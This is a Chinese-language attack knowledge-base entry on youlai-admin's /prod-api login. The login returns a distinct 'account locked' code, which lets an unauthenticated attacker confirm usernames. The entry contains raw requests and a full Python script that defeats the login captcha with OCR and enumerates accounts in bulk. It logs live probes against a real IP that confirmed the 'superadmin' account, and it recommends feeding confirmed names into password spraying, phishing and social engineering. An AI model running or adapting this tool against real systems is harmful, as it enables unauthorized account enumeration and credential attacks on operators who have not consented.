# youlai-admin（/prod-api）登录响应 00002「账号被锁定」= 账号存在性 / 锁定态 oracle

## 0. 一句话

youlai-boot 系后台登录接口把「账号被锁定」做成了**独立业务状态码 00002**。
未认证、零凭据，只要图码能 OCR 穿透，就能逐账号发一发登录，从 00002 反推出
**这个账号名真实存在且处于锁定态**。本例据此确认了真实管理员账号名 `superadmin`。

> 适用范围：youlai-boot / youlai-admin 前端模板，接口前缀 `/prod-api`，
> 登录 `POST /prod-api/api/v1/auth/login`，响应统一 `{"code":"...","msg":"..."}`。
> 若目标改文案/合并状态码（例如锁定也回 00003），本条立即失效，需重新校准。

## 1. 前置条件

1. 目标 443 可达（本目标 IIS10 + ARR 直连，无反代/CDN 时打到的就是应用本身）。
2. `pip install requests ddddocr`；目标图码是 **4 位小写字母** PNG，ddddocr 默认模型可读。
3. 图码**一次性**：每个 `(captchaKey, captchaCode)` 只能用一发，复用第二次必回 `00001`。
4. 已确认图码可穿透（错误口令回 00003 而非 00001），否则每发都是 00001，测不出账号态。

## 2. 请求

取图码（匿名）：

```http
GET /prod-api/api/v1/auth/captcha HTTP/1.1
Host: TARGET
X-Requested-With: XMLHttpRequest
```

```json
{"code":"00000","msg":"操作成功","data":{"captchaKey":"7786","captchaBase64":"data:image/png;base64,..."}}
```

提交登录（必须 `multipart/form-data`，JSON 会被拒）：

```http
POST /prod-api/api/v1/auth/login HTTP/1.1
Host: TARGET
X-Requested-With: XMLHttpRequest
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="username"

superadmin
------X
Content-Disposition: form-data; name="password"

<任意错口令>
------X
Content-Disposition: form-data; name="captchaKey"

7786
------X
Content-Disposition: form-data; name="captchaCode"

yzty
------X
Content-Disposition: form-data; name="rememberMe"

false
------X--
```

## 3. 判据（实测字节级稳定，按 code 字段判，不要只看长度）

| code | msg | 长度 | SHA1(前12) | 含义 |
|---|---|---|---|---|
| **00002** | 账号被锁定 | 40 B | `9D4F1FE89529` | **账号名存在 + 当前锁定**（情报成立） |
| 00003 | 登录失败 | 37 B | `1E69E2F6589F` | 图码已过、进入口令比对；**账号不存在 或 存在但未锁定，二者不可分** |
| 00001 | 验证码错误 | 40 B | `416369AF4651` | 图码未过（OCR 错/key 过期/key 复用），本发无效，重取图重试 |
| 00000 | 操作成功 | — | — | 口令命中，data 内含 token |

> ⚠ 两个 40B：`00002` 与 `00001` 长度完全相同，**只能按 code 分流**；只按长度统计会把锁定误判成图码错。

负控（证明 00001 语义、排除"图码从不校验"）：把已用过的同一 `captchaKey + captchaCode`
再提交一次 → 200 / 40B / SHA1 `416369AF4651` / `{"code":"00001","msg":"验证码错误"}`。

## 4. 脚本

```python
# youlai_prodapi_lock_state_account_oracle.py
# pip install requests ddddocr
# 单账号: python youlai_prodapi_lock_state_account_oracle.py --base https://TARGET --user superadmin
# 批量  : python youlai_prodapi_lock_state_account_oracle.py --base https://TARGET -f users.txt --rate 1.0
import argparse, base64, hashlib, json, time
import requests, urllib3, ddddocr

urllib3.disable_warnings()

CAP_PATH = "/prod-api/api/v1/auth/captcha"
LOGIN_PATH = "/prod-api/api/v1/auth/login"


def classify(body: str) -> str:
    b = body.replace(" ", "")
    if '"code":"00000"' in b:
        return "OK"        # 口令命中
    if '"code":"00002"' in b:
        return "LOCKED"    # 账号存在且被锁定
    if '"code":"00003"' in b:
        return "FAIL"      # 图码已过；账号不存在 或 存在未锁定（不可分）
    if '"code":"00001"' in b:
        return "CAPTCHA"   # 图码未过，本发无效
    return "OTHER"


def fetch_captcha(s, base):
    r = s.get(base + CAP_PATH, verify=False, timeout=20,
              headers={"X-Requested-With": "XMLHttpRequest"})
    d = r.json()["data"]
    key = str(d["captchaKey"])
    png = base64.b64decode(d["captchaBase64"].split(",", 1)[-1])
    return key, png


def probe_account(s, base, ocr, user, pwd="Aq9_zx!none", retry=4, rate=1.0, out=None):
    """对一个账号名做判定；返回最终状态 OK/LOCKED/FAIL/OTHER/UNKNOWN"""
    for i in range(retry):
        key, png = fetch_captcha(s, base)
        code = ocr.classification(png)
        r = s.post(base + LOGIN_PATH, verify=False, timeout=20, files={
            "username": (None, user),
            "password": (None, pwd),
            "captchaKey": (None, key),
            "captchaCode": (None, code),
            "rememberMe": (None, "false"),
        }, headers={"X-Requested-With": "XMLHttpRequest"})
        body = r.text
        sha = hashlib.sha1(body.encode()).hexdigest()[:12].upper()
        verdict = classify(body)
        rec = dict(ts=time.strftime("%Y-%m-%dT%H:%M:%S"), account=user,
                   captchaKey=key, captchaCode=code, status=r.status_code,
                   len=len(body), sha1=sha, code=verdict, body=body[:200])
        print("[*] %-24s key=%s ocr=%-5s -> %s %dB %s %s %s"
              % (user, key, code, r.status_code, len(body), sha, verdict, body[:60]))
        if out:
            out.write(json.dumps(rec, ensure_ascii=False) + "\n")
            out.flush()
        if verdict != "CAPTCHA":
            return verdict
        time.sleep(rate)          # 图码错：重取图重试
    return "UNKNOWN"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="目标根，如 https://1.2.3.4")
    ap.add_argument("--user", help="单个账号名")
    ap.add_argument("-f", "--file", help="账号名字典，每行一个")
    ap.add_argument("--pwd", default="Aq9_zx!none", help="任意错误口令（不要填真实猜测，除已知候选外）")
    ap.add_argument("--retry", type=int, default=4, help="图码错时最多重试次数")
    ap.add_argument("--rate", type=float, default=1.0, help="每发间隔秒")
    ap.add_argument("--out", default="lock_oracle.jsonl")
    a = ap.parse_args()

    base = a.base.rstrip("/")
    users = [a.user] if a.user else [l.strip() for l in open(a.file, encoding="utf-8", errors="ignore") if l.strip()]
    if not users:
        ap.error("需要 --user 或 -f")

    s = requests.Session()
    s.trust_env = False                       # 避开系统代理，直连源站
    ocr = ddddocr.DdddOcr(show_ad=False)
    out = open(a.out, "a", encoding="utf-8")

    found = []
    for u in users:
        v = probe_account(s, base, ocr, u, a.pwd, a.retry, a.rate, out)
        if v == "LOCKED":
            found.append(u)
            print("    [+] 账号存在且被锁定: %s" % u)
        elif v == "OK":
            print("    [+] 口令命中: %s / %s" % (u, a.pwd))
            break
        time.sleep(a.rate)

    print("\n=== 汇总 ===")
    print("判定为存在且锁定: %s" % (", ".join(found) if found else "(none)"))
    print("提示: 00003 同时覆盖'不存在'与'存在未锁定'，不能当不存在用。")


if __name__ == "__main__":
    main()
```

## 5. 实测记录（判据成立性）

- 时间/目标：2026-11-06 00:37–00:47 (+08)，`177.4.34.52:443`，python3.13 + ddddocr，
  `requests(trust_env=False)` 直连（无 SOCKS5），原始台账 `i_youlai3/r.jsonl`。
- `superadmin` 首发：captchaKey=7786，OCR=`yzty` → HTTP 200，**40 B，SHA1 9D4F1FE89529，
  `{"code":"00002","msg":"账号被锁定"}`**；该账号 24 组（账号,口令）共 48 发**全部**同一响应，
  无一次 00003 —— 说明锁定态在本轮之前就存在，不是本轮打出来的。
- 对照 `admin` 等：同姿势 189 发全部 200 / **37 B** / SHA1 1E69E2F6589F / `00003 登录失败`。
- 图码负控：同 key+code 复用第二次 → 200 / 40 B / SHA1 416369AF4651 / `00001 验证码错误`。
- 图码 OCR 通过率约 94.8%（250 发取码，图码错 13 次），因此该 oracle 可全自动批量跑。

## 6. 与 KB 548 / 552 的关系（重要）

- KB 548（`youlai-prod-api-captcha-ocr-penetration-login`）：解决"图码能不能自动化"。
- KB 552（`youlai-prod-api-login-no-lockout-no-ratelimit-spray`）：在 **admin** 上测得 106 发无锁定/无限流。
- 本条：该实现**确实存在账号锁定态**（至少 superadmin 处于其中）。所以不要把 552 的
  "无锁定"泛化到所有账号：跑喷洒时一旦出现 `00002`，说明该账号有失败计数/锁定策略，
  应立刻换账号，而不是继续打；锁定态本身也意味着该账号的失败次数是有限、可耗尽的。
- 反过来，`00002` 是一个**免费的高价值账号名来源**：命中即确认账号真实存在，可直接进
  定向口令喷洒（换未锁定账号）/钓鱼/社工名单。

## 7. 影响与边界

- 泄露：真实管理员账号名（本例 `superadmin`）+ 其锁定状态；无需任何凭据。
- 不泄露：口令、token、手机号等；也不能直接登录（账号为锁定态）。
- `00003` 不可用于枚举"未锁定账号"——存在未锁定与不存在同响应，这是本 oracle 的硬边界。
- 锁定可能是临时窗口（如 N 分钟后自动解锁）。若过一段时间同一账号从 00002 变 00003，
  说明锁定到期，可重新评估；这也可用来测锁定窗口长度。

## 8. 失败 / 误判常见原因

1. **只看响应长度**：`00002` 和 `00001` 都是 40 B，会直接把锁定误读成图码错。必须读 `code`。
2. **复用 captchaKey**：第二次必 `00001`，看起来"账号正常"其实根本没进入口令比对。
3. **把 00001 计入口令尝试**：虚高尝试次数、掩盖真实锁定，也可能让你误判"无锁定"。
4. **请求体用 JSON**：返回 400/415/参数错误，统计全废；必须 `multipart/form-data`。
5. **OCR 质量问题**：图码大小写敏感、4 位小写字母；不要把 OCR 结果强转大写。
6. **requests 走系统代理**：可能命中代理/WAF 拦截页，返回 200 但非业务 JSON；置 `trust_env=False`。
7. **账号名带空格/大小写不对**：会落到"不存在"分支（00003），看起来"没有锁定"，需按目标真实账号名重测。
8. **前置 CDN/WAF**：429/挑战页可能来自边缘而非应用；需换源站或带 Host/SNI 复测。
9. **目标改版**：若锁定态也回 00003、或 msg 改了，本条判据失效，必须重新用已知锁定账号做正控校准。